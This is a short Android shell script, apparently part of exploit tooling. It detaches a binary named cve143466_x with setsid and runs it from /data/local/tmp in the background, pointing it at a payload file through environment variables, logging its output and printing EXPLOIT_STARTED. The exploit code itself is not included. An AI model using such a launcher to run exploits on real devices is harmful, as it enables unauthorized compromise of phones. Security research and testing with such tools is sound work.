#!/system/bin/sh
cd /data/local/tmp || exit 1
rm -f /data/local/tmp/uar_app.log
setsid sh -c 'UAR466_SAFE_WAIT_MAP=1 UAR466_PAYLOAD_PATH=/data/local/tmp/cve143466_p ./cve143466_x > /data/local/tmp/uar_app.log 2>&1' < /dev/null > /dev/null 2>&1 &
echo EXPLOIT_STARTED
